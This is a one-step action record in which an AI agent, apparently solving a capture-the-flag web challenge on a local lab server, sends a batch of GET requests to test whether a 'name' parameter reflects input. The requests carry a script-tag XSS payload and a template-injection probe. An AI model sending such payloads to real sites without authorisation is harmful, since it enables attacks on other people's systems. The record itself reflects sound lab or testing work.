# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证 /page?name= 是否反射输入","directly_call_identifier":"page_name_param_reflection_check","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32787","concurrent":3,"keyword":"XSS","max-body-size":4096,"method":"GET","paths":"/page?name=testXSSprobe\n/page?name=\u003cscript\u003ealert('XSS')\u003c/script\u003e\n/page?name={{constructor.constructor('return this')()}}","timeout":10},"next_movements":[{"content":"验证 /page?name= GET 参数反射并尝试触发 XSS","id":"extract_flag","op":"doing"}]}
```

